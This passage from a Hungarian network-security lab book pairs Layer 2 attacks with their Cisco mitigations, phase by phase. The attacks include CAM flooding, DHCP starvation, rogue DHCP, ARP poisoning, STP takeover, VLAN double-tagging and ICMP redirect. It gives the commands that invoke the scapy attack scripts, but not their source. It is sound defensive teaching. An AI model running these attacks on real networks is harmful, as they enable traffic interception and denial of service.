**(2) Megfigyelés:** a CAM megtelik (S1: `show mac address-table count`, a sima 2960 ~8024 szabad bejegyzésből szinte 0 marad), és a switch már nem tanulja be az új forrás‑MAC‑eket. A gateway a véletlen forrás‑MAC‑ekről érkező UDP‑csomagokra ICMP port‑unreachable választ küld vissza; mivel ezek cél‑MAC‑e nincs a táblában, a switch *unknown unicast*‑ként az Fa0/1‑re (PC‑V) is kiküldi őket. A támadás elején, amíg a CAM még tanul, ugyanezek a válaszok csak a Fa0/3‑ra mennek vissza — a különbség így mérhető. Ha a gateway MAC‑bejegyzése is kiesik a táblából, a gatewaynek címzett támadó keretek is minden portra kerülnek.

- Linux / macOS: `sudo tcpdump -i <iface> -n ether host <GW‑MAC>` (a szűrő a gateway MAC‑ét forrásként és célként is illeszti, így a visszatérő ICMP‑válaszokat is látod)
- Windows / Wireshark display filter: `ether host <GW‑MAC>`

> **Miért nem broadcast a cél?** Ha a támadó broadcast cél‑MAC‑re küldene, a switch akkor is minden portra továbbítaná a kereteket, ha a CAM üres lenne. Az „idegen forgalom” megjelenése így nem bizonyítaná a hub‑módot — ezért használ a szkript unicast célcímet. Ugyanilyen okból nem használunk `not arp` szűrőt: a generált forgalom IP/UDP, nem ARP.

**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml port-security
```

**(4) Újratámadás:** futtasd újra az 1. lépés parancsát. Most a Fa0/3 `violation shutdown` miatt **err-disabled** állapotba kerül (Fa0/1-en `restrict` + sticky), a CAM nem telik meg.

> **Fontos:** a következő fázis előtt hozd vissza a Fa0/3-at (lásd a 23. fejezet err-disabled visszaállítását).

------------------------------------------------------------------------

### 2. fázis — MAC spoofing → Port Security (sticky)

Előbb jegyezd fel a PC-V MAC-címét, és írd a `<PC-V-MAC>` helyére:

| Platform | Parancs |
|---|---|
| Linux | `ip link show eth0` (vagy `cat /sys/class/net/eth0/address`) |
| macOS | `networksetup -getmacaddress en0` |
| Windows | `getmac` (PowerShell: `Get-NetAdapter | Select Name,MacAddress`) |

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/mac_spoof.py eth0 <PC-V-MAC>
```

**(2) Megfigyelés:** az S1 syslogjában `port-security violation` üzenet.\
**(3) Védelem:** már aktív az 1. fázisból (sticky port security).\
**(4) Újratámadás:** a port lezár / a violation jelez. A továbblépés előtt szükség esetén állítsd vissza a portot.

------------------------------------------------------------------------

### 3. fázis — DHCP starvation → DHCP Snooping

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/dhcp_starve.py eth0 250
```

**(2) Megfigyelés:** az R1-en sok hamis DHCP-binding keletkezik, a PC-V **nem kap IP-címet**.\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml dhcp-snooping
```

**(4) Újratámadás:** az untrusted porton rate-limit lép életbe, a hamis DHCP-üzeneteket a switch eldobja.

------------------------------------------------------------------------

### 4. fázis — Rogue DHCP (DHCP spoofing) → DHCP Snooping (trust)

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/rogue_dhcp.py eth0
# opcionális: sudo python attacker/rogue_dhcp.py eth0 <rogue_ip> <gateway_ip>
```

majd a PC-V-n kérj új címet (DHCP renew):

``` bash
# Linux:
sudo dhclient -r eth0 && sudo dhclient eth0
# macOS:
sudo ipconfig set en0 DHCP
```

``` powershell
# Windows (parancssor/PowerShell, rendszergazdaként):
ipconfig /release
ipconfig /renew
```

**(2) Megfigyelés:** a PC-V a hamis DHCP-szervertől kap címet, ezért a gateway/DNS a támadó címe lesz (nem a legitim `172.16.10.1`). Ellenőrzés a PC-V-n: Linuxon `ip route get 8.8.8.8`, macOS-en `route -n get 8.8.8.8`, **Windowson `ipconfig`** (nézd az „Alapértelmezett átjáró / Default Gateway" sort). Wireshark-szűrő a DHCP-forgalomra: `bootp`.\
**(3) Védelem:** a `dhcp-snooping` már aktív a 3. fázisból (a trust-beállítás a routeri/uplink portra).\
**(4) Újratámadás:** a PC-V már csak legitim lease-t kap, helyes gateway-jel (`172.16.10.1`).

------------------------------------------------------------------------

### 5. fázis — ARP poisoning (MITM) → Dynamic ARP Inspection (DAI)

Előbb derítsd ki a PC-V IP-jét (`<PC-V-IP>`), a gateway `172.16.10.1`.

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/arp_spoof.py eth0 <PC-V-IP> 172.16.10.1
```

**(2) Megfigyelés:** a PC-V-n az `arp -a` (vagy Linuxon `ip neigh`) parancs — a gateway MAC-címe a **támadó** MAC-címe lett → a forgalom a támadón megy át. Wireshark-szűrő: `arp` (látod a hamis ARP-válaszokat).\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml dai
```

**(4) Újratámadás:** a DAI-statisztikában nő a `dropped`, az ARP-tábla **nem** változik.

------------------------------------------------------------------------

### 6. fázis — STP root takeover → BPDU Guard + Root Guard

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/stp_takeover.py eth0
```

**(2) Megfigyelés:** védelem nélkül az eszközön `show spanning-tree root` szerint a **támadó** lett a root bridge → átfolyik rajta a forgalom.\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml stp-guard
```

**(4) Újratámadás:** a Fa0/3 err-disabled lesz, a syslog jelez.

> A következő fázis előtt hozd vissza a Fa0/3-at (23. fejezet).

------------------------------------------------------------------------

### 7. fázis — VLAN hopping (DTP) → DTP tiltása, fix access portok

**(1) Támadás / felderítés** (ATTACKER):

``` bash
sudo python attacker/vlan_hop_recon.py eth0
```

**(2) Megfigyelés:** a szkript DTP- és 802.1Q-címkézett forgalmat figyel. A baseline-ban a Fa0/3 `static access` módban van, de a DTP egyeztetés bekapcsolva maradt, ezért DTP-keret látható; a port így nem egyeztethető trunkká. A védelem után (`switchport nonegotiate`) DTP nem jelenik meg. Ellenőrzés az eszközön: `show interfaces fa0/3 switchport` (Administrative/Operational Mode, Negotiation of Trunking).\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml vlan-hop
```

**(4) Újratámadás / ellenőrzés:** futtasd újra a szkriptet — nincs DTP/802.1Q a user-porton; a portok fix access módban vannak, a nem használt portok le vannak tiltva.

------------------------------------------------------------------------

### 8. fázis — CDP recon + nyílt Telnet → Switch hardening

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/cdp_telnet_recon.py eth0 10.0.99.1
```

**(2) Megfigyelés:** a CDP-ben látszik az IOS-verzió, és a Telnet nyitva van (titkosítatlan bejelentkezés).\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml hardening
```

**(4) Újratámadás:** nincs CDP, csak SSHv2, a Telnet elutasítva.

------------------------------------------------------------------------

### 9. fázis — 802.1Q double-tagging → natív VLAN hardening + pruning

Ehhez a fázishoz kell a **PC-W** (VLAN 20) az S2 Fa0/1-en. Indíts rajta csomagfigyelőt az ICMP-re:

``` bash
# Linux / macOS:
sudo tcpdump -i <iface> -n icmp     # eth0 (Linux) / en0 (macOS)
```

Windowson a **Wireshark**-ban a **Display filter** mezőbe írd: `icmp` (vagy `tshark -i "Ethernet" -f icmp`).

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/vlan_double_tag.py eth0 172.16.20.10
```

A külső címke alapértelmezése `10`: a támadó az S1 Fa0/3-on (access VLAN 10) van, és a sebezhető baseline-ban az S1↔S2 trunk (Fa0/24) natív VLAN-ja is 10. A double-tagginghez a kettőnek meg kell egyeznie; más topológiához a 3. argumentummal felülírható.

**(2) Megfigyelés:** a PC-W (VLAN 20) **ICMP-t kap** a VLAN 10-es támadótól — a dupla címke átvitte a keretet a másik VLAN-ba.\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml native-vlan-hardening
```

**(4) Újratámadás:** futtasd **újra** a double-tagging támadást — most a keret **nem** jut el a VLAN 20-ba.

> **Megjegyzés — alternatív védelem: `vlan dot1q tag native`.** A fenti BLACKHOLE-módszer mellett létezik egy másik bevált technika is: a globális `vlan dot1q tag native` parancs, amely a natív VLAN-t is **címkézve** küldi a trunkon. Ilyenkor a támadó külső (natív) címkéjét a switch nem fogadja el natívnak, mert minden — a natív VLAN-ba tartozó — keret is címkét visel, így a double-tagging meghiúsul. A két védelem közti különbség:
>
> - **NATIVE_BLACKHOLE (jelen labor):** a natív VLAN egy üres, dedikált VLAN-ra (999) billen, amelyben nincs host és nincs SVI sem. Előnye: a címkézetlen keretek garantáltan egy „semmi” VLAN-ba hullanak. Hátránya: megváltozik a natív VLAN azonosítója, így ha például a menedzsment ültetnéd a natívba, az ütközne ezzel a beállítással.
> - **`vlan dot1q tag native`:** a natív VLAN marad, de **címkével** utazik. Előnye: a natív VLAN tartalma (akár menedzsment) érintetlen marad, ez az IEEE 802.1Q-nak megfelelő szigorú megoldás. Hátránya: csak **valós IOS-on** (és GNS3/EVE-NG/CML emulátoron) támogatott (Cisco 2960 is tudja); emellett a trunk mindkét végén konzisztensen kell érvényesülnie, és a régebbi/embedded eszközök nem tolerálják a címkézett natív kereteket.
>
> Ebben a laborban azért maradt a BLACKHOLE-megoldás, mert a fizikai és emulált labor-környezetben egyaránt futtatható és a leglátványosabb, de valós hálózatban — ha a natív VLAN-ban kell hagyni a menedzsmentet — a `vlan dot1q tag native` az erősebb választás.

------------------------------------------------------------------------

### 10. fázis — IP spoofing → IP Source Guard

> **KRITIKUS SORREND:** az `ip-source-guard` csak a `dhcp-snooping` UTÁN tölthető fel (lásd 3. fázis). Ha ezt kihagynád, minden user-forgalom elesik. Lásd a 23. fejezetet.

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/ip_spoof.py eth0 172.16.10.50
```

**(2) Megfigyelés:** védelem nélkül a hamis forrás-IP látszik a dróton. Linuxon/macOS-en `tcpdump -i <iface> -n`, Windowson Wireshark — a forrás-IP oszlopban feltűnik a hamisított cím (szűrő: `ip.src == <hamis-IP>`).\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml ip-source-guard
```

**(4) Újratámadás:** a kereteket a hardver eldobja; ellenőrzés az eszközön: `show ip verify source`.

------------------------------------------------------------------------

### 11. fázis — LLDP recon → LLDP tiltása user-portokon

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/lldp_recon.py eth0 --inject
```

**(2) Megfigyelés:** a baseline-ban az LLDP be van kapcsolva, ezért a szkript LLDPDU-kat lát (rendszernév, portok), és hamis LLDPDU is injektálható.\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml lldp-hardening
```

**(4) Újratámadás:** a user-portokon nincs LLDP TX/RX (`show lldp interface Fa0/1`), így a szkript nem lát több LLDPDU-t.

> **Platformfüggő:** egyes IOS-buildeken csak globális `no lldp run` létezik portszintű parancs helyett. Első alkalommal teszteld a saját IOS-odon.

------------------------------------------------------------------------

### 12. fázis — ICMP redirect (gateway MITM) → `no ip redirects` a routeren

> **Előfeltétel a PC-V-n (csak Linux!):** a modern Linux alapból tiltja a redirecteket (épp ez a tanulság!). A demóhoz a PC-V-n ideiglenesen engedélyezd:
>
> ``` bash
> sudo sysctl -w net.ipv4.conf.all.accept_redirects=1
> sudo sysctl -w net.ipv4.conf.eth0.accept_redirects=1
> ```
>
> **macOS / Windows:** ezeken a rendszereken nincs linuxos `sysctl`; a 12. fázishoz használj **Linux áldozat VM-et**, a támadógép lehet Windows/macOS/Linux is.

**(1) Támadás** (ATTACKER):

``` bash
sudo python attacker/icmp_redirect.py eth0 <PC-V-IP> 172.16.10.1
```

A 4. argumentum opcionális: alapértelmezés szerint a cél `8.8.8.8/32`, így a fenti parancs pontosan az alábbi `ip route get 8.8.8.8` megfigyelést eredményezi. Más célhoz add meg 4. argumentumként (pl. `203.0.113.5/32`).

**(2) Megfigyelés:** a PC-V route-táblája a támadón át vezet — ellenőrzés a PC-V-n: Linux `ip route get 8.8.8.8` / `ip route`, macOS `netstat -rn`, Windows `route print`. Wireshark-szűrő: `icmp.type == 5`.\
**(3) Védelem** (PC-A):

``` bash
python push_config.py inventory.yml configs/mitigations.yml icmp-redirect
```

**(4) Újratámadás:** futtasd újra a támadást, majd ellenőrizd a PC-V route-tábláját és a routert: `show ip interface Gi0/1.10 | include redirects` — „ICMP redirects are never sent”. Az R1-es `no ip redirects` a router által küldött redirecteket tiltja; a tanulság, hogy a hostnak sem szabad vakon elfogadnia redirectet (Linuxon `accept_redirects=0`).

## 23. Kritikus sorrend és fázisközi figyelmeztetések

Ezeket a `mitigations.yml` fejléce is említi („lásd a 23. fejezet") — ezek a leggyakoribb elakadások forrásai:

1.  **IP Source Guard csak DHCP Snooping UTÁN.** A 10. fázis `ip-source-guard` szekciója a snooping binding-táblájából dolgozik. Ha előbb töltöd fel, mint a `dhcp-snooping`-ot (3. fázis), **minden** user-forgalom elesik. (Ezt érdemes szándékosan is megmutatni hibakeresési gyakorlatként.)
2.  **Double-tagging újrafuttatása.** A `native-vlan-hardening` (9v) feltöltése után **futtasd újra** a 9. fázis támadását, hogy lásd a védelem hatását.
3.  **12. fázis: `accept_redirects=1` a PC-V-n.** A redirect-demóhoz a PC-V-n engedélyezni kell a redirectek elfogadását (lásd 12. fázis). A lecke épp az, hogy éles rendszeren ez miért van tiltva.
4.  **err-disabled portok helyreállítása.** A 2. fázis (`violation shutdown`) és a 6. fázis (BPDU Guard) után a Fa0/3 **err-disabled** állapotba kerülhet. A **következő támadás futtatása ELŐTT** állítsd helyre a portot az eszköz konzolján/SSH-n:

```text
configure terminal
interface fa0/3
shutdown
no shutdown
end
```

Alternatíva: `errdisable recovery cause psecure-violation` (automatikus visszaállás).

------------------------------------------------------------------------

# V. RÉSZ — Lezárás

## 24. A beállítások ellenőrzése (`verify.py`)

A 12 fázis védelmeinek feltöltése után futtasd az ellenőrzőt a PC-A-n (aktív venv):

``` bash
python verify.py inventory.yml
```

További kapcsolók:

``` bash
python verify.py inventory.yml --verbose             # a nyers show-kimenetekkel (hibakereséshez)
python verify.py inventory.yml --json eredmeny.json  # gépi kiértékeléshez (JSON export)
python verify.py inventory.yml --only S1             # csak egy eszköz ellenőrzése
```

**Mit csinál:** **30 ellenőrzést** futtat. Minden ellenőrzés pozitív (KELL szerepelnie) és/vagy negatív (NEM SZABAD szerepelnie) regex-mintákkal nézi meg az eszköz `show`-kimenetét. A szkript **nem ad jegyet és nem pontoz** — minden sornál kiírja, hogy **Pipa** (a védelem a helyén van) vagy **Hiba** (hiányzik/rossz a beállítás), a végén pedig összesíti: `Átment ellenőrzések: X / Y` (a `Y` a ténylegesen futtatott ellenőrzések száma; mindhárom eszköz elérhető esetén 30), és felsorolja a hibás sorokat.

A szkript **kilépési kódja 0, ha minden (elérhető eszközön futtatott) ellenőrzés átment**, és 1, ha legalább egy megbukott vagy **egyik eszköz sem érhető el** (CI-barát, nem ad hamis „zöldet” üres futásra). Az eredményt (`Átment ellenőrzések: ___/30`) írd be a `docs/hallgatoi-feladatlap.md` **„Automatikus ellenőrzés"** szakaszában lévő `Átment ellenőrzések: ___ / 30` sorába.

## 25. Reflexió (adatvédelmi lap)

A 12. fázis után töltsd ki a `docs/reflexios-lap.md`-et. Ez a MITM-támadások **adatvédelmi** vonatkozásait dolgozza fel:

- mit lát a támadó HTTP vs. HTTPS esetén (és mit árul el a TLS SNI),
- DNS vs. DoH vs. DNSSEC különbségei,
- a Layer 2-védelmek párosítása GDPR-elvekkel,
- dilemmakérdések.

**A nagy tanulság:** a titkosítás (HTTPS, DoH, DNSSEC) sem véd, ha a Layer 2-alap nincs megerősítve — a támadó a switch szintjén közéékelődhet. Az oktatói megoldókulcs a `docs/index-es-deploy-checklist.md`-ben van.

## 26. Visszaállítás a következő csoportnak

A labor végén állítsd vissza a védtelen kiinduló állapotot:

``` bash
python push_config.py inventory.yml configs/baseline.yml
```

Majd takarítsd a maradékokat az eszközökön (konzol/SSH):

- **sticky MAC-ek**: `clear port-security sticky interface fa0/1` / `fa0/3`, majd ha kell `clear port-security all`,
- **DHCP snooping binding-ek**: `clear ip dhcp snooping binding` (a teljes tábla) vagy `clear ip dhcp snooping binding 172.16.10.x`,
- **DAI-statisztika** (opcionális): `clear ip arp inspection statistics`,
- **err-disabled portok**: `interface fa0/3` → `shutdown` / `no shutdown`, vagy globálisan `errdisable recovery cause psecure-violation` / `errdisable recovery cause bpduguard`.

A 12. fázis miatt a **Linux** PC-V-n érdemes a redirect-elfogadást visszaállítani a biztonságos alapértelmezésre (macOS/Windows PC-V-t csak újraindítással vagy a hálózati beállítások UI-jával állítsd vissza):

``` bash
sudo sysctl -w net.ipv4.conf.all.accept_redirects=0
sudo sysctl -w net.ipv4.conf.eth0.accept_redirects=0
```

## 27. Hibakeresési gyorslista

| Tünet | Valószínű ok / teendő |
|------------------------|-----------------------------------------------|
| `UnicodeDecodeError: 'charmap' codec can't decode ...` (főleg Windows, magyar locale) | Az `open()` locale-kódolást használt UTF-8 helyett. **Javítva:** a `push_config.py` és a `verify.py` explicit `encoding="utf-8"`-fel nyit. **Ne állítsd át a fájlt Latin-1/cp1250-re!** Az csak átmeneti kerülőút; a repo egységesen UTF-8 (lásd `.editorconfig`, `.gitattributes`). Régi verziókhoz tartalék: `set PYTHONUTF8=1` (Windows CMD) / `$env:PYTHONUTF8=1` (PowerShell) / `export PYTHONUTF8=1`. |
| netmiko timeout / auth hiba | Rossz IP vagy jelszó az `inventory.yml`-ben; az eszköz nem elérhető a VLAN 99-en; az SSH nincs felhozva (`crypto key generate rsa`) |
| Push után „parancs nem ismert" | A YAML-blokkból hiányzik az explicit `exit` (a `push_config.py` nem szúr be automatikusat) |
| A támadás „nem csinál semmit" | Nincs root/rendszergazda jog; rossz interfésznév (`eth0` / `en0` / `Ethernet` helyett más — nézd `python -c "from scapy.all import get_if_list; print(get_if_list())"`); Windowson nincs Npcap, macOS-en nincs libpcap; a virtuális switch portja nem promiscuous/trunk-áteresztő |
| Minden user-forgalom elesik a 10. fázisban | Az IPSG-t a DHCP snooping ELŐTT töltötted fel — előbb `dhcp-snooping`, utána `ip-source-guard` |
| A 8. fázisban nincs Telnet-próba | A baseline vty-blokkjából kimaradt a `transport input telnet ssh` |
| A 12. fázis nem működik | Linux PC-V-n nincs `accept_redirects=1`, vagy az `rp_filter` eldobja — ideiglenesen kapcsold ki; macOS/Windows áldozat helyett használj Linux VM-et |
| A `verify.py` egy védelemnél buktat, pedig beállítottad | Platform-/IOS-függő `show`-kimenet; nézd meg `--verbose`-zal, és igazítsd a YAML/regex párost a saját IOS-odhoz |
| `(.venv)` nem látszik a parancssor elején | Nincs aktiválva a venv — aktiváld újra (lásd 9. fejezet), különben rossz Python/csomagok futnak |

## 28. Hogyan tovább — bővítés (13–16. fázis)

A labor ugyanezzel a ritmussal (támadás → védelem → verify) négy további fázissal bővíthető. A teljes értékelő táblázat és a scapy-vázak a gyökérben lévő `AGENTS.md` RÉSZ 0-ban vannak:

1.  **13. HSRP/VRRP/GLBP eltérítés** — gateway-MITM FHRP-n át → védelem: `standby … authentication md5`
2.  **14. IPv6 RA spoofing** (rogue Router Advertisement) → védelem: `ipv6 nd raguard`
3.  **15. DHCPv6 starvation/spoofing** → védelem: `ipv6 dhcp guard` (a 14. UTÁN)
4.  **16. VTP injection** (a VLAN-adatbázis felülírása) → védelem: `vtp mode transparent` / VTPv3

> **Biztonsági megkötés mindvégig:** a labor kizárólag izolált, oktatási szegmensen futtatható. A scapy-szkriptek valódi L2/L3 támadásokat hajtanak végre — éles vagy intézményi hálózaton futtatni őket tilos.

------------------------------------------------------------------------

*A könyv vége. Ez a könyv a korábbi mester- és végigvezető dokumentáció összevont, lépésről lépésre követhető, önálló változata — minden szükséges tartalom benne van.*
